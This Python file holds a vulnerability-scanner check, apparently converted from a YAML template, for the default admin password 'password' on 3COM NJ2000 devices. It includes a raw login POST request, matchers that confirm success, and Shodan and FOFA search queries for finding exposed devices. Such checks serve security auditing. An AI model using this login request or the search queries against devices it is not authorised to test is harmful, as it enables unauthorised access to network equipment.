# -*- coding: utf-8 -*-
# POC: 3COM NJ2000 - Default Login  [severity: high]
# 源文件: 3com-nj2000-default-login.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '3com-nj2000-default-login',
 'info': {'name': '3COM NJ2000 - Default Login',
          'author': 'daffainfo',
          'severity': 'high',
          'description': '3COM NJ2000 contains a default login vulnerability. Default admin login '
                         "password of 'password' was found. An attacker can obtain access to user "
                         'accounts and access sensitive information, modify data, and/or execute '
                         'unauthorized operations.',
          'reference': ['https://www.manualslib.com/manual/204158/3com-Intellijack-Nj2000.html?page=12'],
          'classification': {'cvss-metrics': 'CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L',
                             'cvss-score': 8.3,
                             'cwe-id': 'CWE-522'},
          'metadata': {'verified': True,
                       'max-request': 1,
                       'shodan-query': 'http.title:"ManageEngine Password"',
                       'fofa-query': 'body="NJ2000"'},
          'tags': 'default-login,3com,nj2000'},
 'http': [{'raw': ['POST /login.html HTTP/1.1\n'
                   'Host: {{Hostname}}\n'
                   'Content-Type: application/x-www-form-urlencoded\n'
                   '\n'
                   'password=password\n'],
           'matchers-condition': 'and',
           'matchers': [{'type': 'word',
                         'part': 'body',
                         'words': ['<title>3Com Corporation Web Interface</title>',
                                   '<frame name="mainFrame" src="blank.html">'],
                         'condition': 'and'},
                        {'type': 'status', 'status': [200]}]}]}
